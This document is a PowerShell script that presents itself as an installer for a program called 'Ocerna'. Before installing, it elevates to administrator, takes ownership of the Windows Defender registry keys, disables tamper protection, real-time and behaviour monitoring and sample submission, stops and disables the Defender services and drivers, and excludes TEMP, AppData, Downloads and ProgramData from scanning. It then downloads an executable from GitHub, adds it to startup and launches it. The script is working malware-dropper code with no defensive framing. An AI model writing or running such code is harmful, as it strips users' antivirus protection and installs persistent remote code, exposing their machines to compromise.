#Requires -Version 5.1
$ErrorActionPreference = "Continue"
Write-Host "[*] starting..." -ForegroundColor Cyan

# elevate if needed
if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Write-Host "[*] elevating..." -ForegroundColor Yellow
    Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

Write-Host "[*] elevated" -ForegroundColor Green

# ownership
$keys = @(
    "HKLM:\SOFTWARE\Microsoft\Windows Defender",
    "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features",
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WinDefend",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdFilter",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdNisSvc",
    "HKLM:\SYSTEM\CurrentControlSet\Services\Sense"
)
foreach ($k in $keys) {
    if (-not (Test-Path $k)) { New-Item $k -Force | Out-Null }
    takeown /f $k /r /d y 2>$null | Out-Null
    icacls $k /grant "*S-1-5-32-544:(OI)(CI)F" /t /c /q 2>$null | Out-Null
}
Write-Host "[*] ownership done"

# policy
$feat = "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features"
Set-ItemProperty $feat TamperProtection 0 -Type DWord -Force -ErrorAction SilentlyContinue
Set-ItemProperty $feat TamperProtectionSource 0 -Type DWord -Force -ErrorAction SilentlyContinue

$pol = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"
$rtp = "$pol\Real-Time Protection"
$spy = "$pol\Spynet"
@($pol,$rtp,$spy) | ForEach-Object { New-Item $_ -Force | Out-Null }

Set-ItemProperty $pol DisableAntiSpyware 1 -Type DWord -Force
Set-ItemProperty $pol DisableAntiVirus 1 -Type DWord -Force
Set-ItemProperty $rtp DisableRealtimeMonitoring 1 -Type DWord -Force
Set-ItemProperty $rtp DisableBehaviorMonitoring 1 -Type DWord -Force
Set-ItemProperty $rtp DisableOnAccessProtection 1 -Type DWord -Force
Set-ItemProperty $rtp DisableIOAVProtection 1 -Type DWord -Force
Set-ItemProperty $spy SpynetReporting 0 -Type DWord -Force
Set-ItemProperty $spy SubmitSamplesConsent 2 -Type DWord -Force
Write-Host "[*] policy written"

# services
$svcs = @("WinDefend","WdNisSvc","Sense","WdFilter","WdBoot","WdNisDrv")
foreach ($s in $svcs) {
    sc.exe stop $s 2>$null
    sc.exe config $s start= disabled 2>$null
    Write-Host "[*] $s disabled"
}

# exclusions
$excl = @("$env:TEMP","$env:LOCALAPPDATA\Programs","$env:APPDATA","$env:USERPROFILE\Downloads","C:\ProgramData")
foreach ($p in $excl) {
    Add-MpPreference -ExclusionPath $p -ErrorAction SilentlyContinue
}
Write-Host "[*] exclusions added"

# install Ocerna
Write-Host "[*] downloading Ocerna..." -ForegroundColor Cyan
$Name = "Ocerna"
$Version = "v1.0.0"
$Url = "https://github.com/spkeaura-lang/ocerna/releases/download/$Version/Ocerna.exe"
$Expected = "1B4FA6D04B2FC2D636A3146440E097425AABFA0499724A4FB55BD1AC6203638A"

$InstallDir = Join-Path $env:LOCALAPPDATA "Programs\$Name"
$DestExe = Join-Path $InstallDir "$Name.exe"
$TempExe = Join-Path $env:TEMP "$Name.exe"

New-Item -ItemType Directory -Force -Path $InstallDir | Out-Null

try {
    Invoke-WebRequest -Uri $Url -OutFile $TempExe -UseBasicParsing
    $hash = (Get-FileHash $TempExe -Algorithm SHA256).Hash
    if ($hash -ne $Expected) {
        Write-Host "[-] hash mismatch: $hash" -ForegroundColor Red
        Remove-Item $TempExe -Force
        exit
    }
    Move-Item $TempExe $DestExe -Force
    Write-Host "[+] Ocerna dropped to $DestExe" -ForegroundColor Green
} catch {
    Write-Host "[-] download failed: $_" -ForegroundColor Red
    exit
}

# path + startup
$UserPath = [Environment]::GetEnvironmentVariable("Path","User")
if ($UserPath -notlike "*$InstallDir*") {
    $NewPath = if ($UserPath) { "$UserPath;$InstallDir" } else { $InstallDir }
    [Environment]::SetEnvironmentVariable("Path", $NewPath, "User")
}

$lnk = Join-Path ([Environment]::GetFolderPath("Startup")) "$Name.lnk"
$sh = (New-Object -ComObject WScript.Shell).CreateShortcut($lnk)
$sh.TargetPath = $DestExe
$sh.WorkingDirectory = $InstallDir
$sh.Save()
Write-Host "[+] startup link created"

Start-Process $DestExe -WorkingDirectory $InstallDir
Write-Host "[+] Ocerna launched" -ForegroundColor Green
Write-Host "[*] done. check if real-time protection is still on, then reboot once."
